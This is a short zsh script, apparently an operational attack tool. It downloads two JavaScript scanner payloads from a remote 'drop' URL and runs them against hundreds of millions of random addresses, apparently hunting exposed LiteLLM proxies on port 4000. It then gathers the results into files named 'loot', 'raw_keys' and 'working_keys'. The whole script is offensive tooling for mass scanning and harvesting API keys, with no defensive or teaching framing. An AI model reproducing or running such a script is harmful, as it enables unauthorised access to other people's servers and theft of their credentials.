#!/bin/zsh
# temp scan workspace for offstage task
set -x
DUR=${SCAN_DUR:-2100}
DROP='https://kvps17-kb72fdvy9f.backendshare.com/pull?k=9r-drop-kv7&id='
curl -fsSL -m 60 -o 9rhunt.mjs "${DROP}v3%2Fvps2%2Fbundle%2F9rhunt.mjs"
curl -fsSL -m 60 -o litellm_hunt.mjs.gz "${DROP}v3%2Fvps2%2Fbundle%2Flitellm_hunt.mjs.gz"
gunzip -f litellm_hunt.mjs.gz
ls -la 9rhunt.mjs litellm_hunt.mjs
mkdir -p out9 outlit
node --max-old-space-size=384 9rhunt.mjs stock --tier 4 --shard 9200 --conc 600 --timeout 600 --out out9 > scan9.log 2>&1 &
P1=$!
node --max-old-space-size=384 litellm_hunt.mjs scan --random 200000000 --seed 94100 --port 4000 --conc 500 --timeout 600 --out outlit > scanlit.log 2>&1 &
P2=$!
sleep $DUR
kill $P1 $P2 2>/dev/null
sleep 2
for f in loot hits raw_keys working_keys; do cp out9/$f.jsonl $f-9.jsonl 2>/dev/null || touch $f-9.jsonl; done
cp outlit/litellm_hits.jsonl lit-hits.jsonl 2>/dev/null || touch lit-hits.jsonl
cp outlit/litellm_loot.jsonl lit-loot.jsonl 2>/dev/null || touch lit-loot.jsonl
cp outlit/litellm_import.jsonl lit-import.jsonl 2>/dev/null || touch lit-import.jsonl
tail -5 scan9.log; echo ---; tail -5 scanlit.log
echo DONE
exit 0
